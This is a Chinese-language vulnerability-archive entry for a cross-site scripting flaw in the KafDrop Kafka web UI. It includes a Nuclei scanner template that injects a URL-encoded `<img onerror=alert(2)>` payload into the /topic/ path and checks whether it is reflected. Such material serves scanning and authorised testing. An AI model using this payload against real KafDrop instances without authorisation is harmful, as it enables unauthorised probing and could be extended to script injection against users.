---
title: 'kafdrop-xss: KafDrop - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: ''
product: KafDrop
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/kafdrop-xss.yaml
biupoc_url: https://poc.biu.life/ti/gEXCu9ZFfIeSkvxbHteK77bHzKdQXlXe3Tws77FJM7z1OBB8FIUHDjmHtXVMFmXhhs4O_KXV0ySPUkV0SnVNID8
references:
- https://s4e.io/tools/kafdrop-cross-site-scripting-xss
- https://github.com/emadshanab/Custom-Nuclei-Templates-1/blob/main/kafdrop-xss.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/vulnerabilities/other/kafdrop-xss.yaml
- https://github.com/obsidiandynamics/kafdrop
- https://github.com/CharanRayudu/Custom-Nuclei-Templates/blob/main/kafdrop-xss.yaml
- https://heimdalsecurity.com/blog/misconfigured-kafdrop-instances-lead-to-sensitive-data-exposure-for-various-big-companies/
---

# kafdrop-xss: KafDrop - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/gEXCu9ZFfIeSkvxbHteK77bHzKdQXlXe3Tws77FJM7z1OBB8FIUHDjmHtXVMFmXhhs4O_KXV0ySPUkV0SnVNID8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：KafDrop
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

KafDrop contains a cross-site scripting vulnerability. It allows remote unauthenticated attackers to inject arbitrary HTML and/or JavaScript into the response returned by the server.

## PoC

```yaml
id: kafdrop-xss

info:
  name: KafDrop - Cross-Site Scripting
  author: dhiyaneshDk
  severity: high
  description: KafDrop contains a cross-site scripting vulnerability. It allows remote unauthenticated attackers to inject arbitrary HTML and/or JavaScript into the response returned by the server.
  reference:
    - https://github.com/HomeAdvisor/Kafdrop/issues/12
    - https://www.blackhatethicalhacking.com/news/apache-kafka-cloud-clusters-expose-sensitive-data-for-large-companies
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-79,CWE-83
  metadata:
    max-request: 1
  tags: kafdrop,xss,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/topic/e'%22%3E%3Cimg%20src=x%20onerror=alert(2)%3E"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - 'Kafdrop'
          - '<img src=x onerror=alert(2)>'
        part: body
        condition: and

      - type: status
        status:
          - 500
# digest: 4a0a00473045022100cf275052c6088548a8b25a8e6ed21b8ae2fe9f66195de559959d49fe35ee6ca3022044a41396e86fdda4840583e53a8182acaf99a75974ce57c4a34458d7e5fc6236:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_kafdrop-xss-kafdrop-cross-site-scripting.yaml`](../../pocs/2025/2025_kafdrop-xss-kafdrop-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/kafdrop-xss.yaml
- https://s4e.io/tools/kafdrop-cross-site-scripting-xss
- https://github.com/emadshanab/Custom-Nuclei-Templates-1/blob/main/kafdrop-xss.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/vulnerabilities/other/kafdrop-xss.yaml
- https://github.com/obsidiandynamics/kafdrop
- https://github.com/CharanRayudu/Custom-Nuclei-Templates/blob/main/kafdrop-xss.yaml
- https://heimdalsecurity.com/blog/misconfigured-kafdrop-instances-lead-to-sensitive-data-exposure-for-various-big-companies/
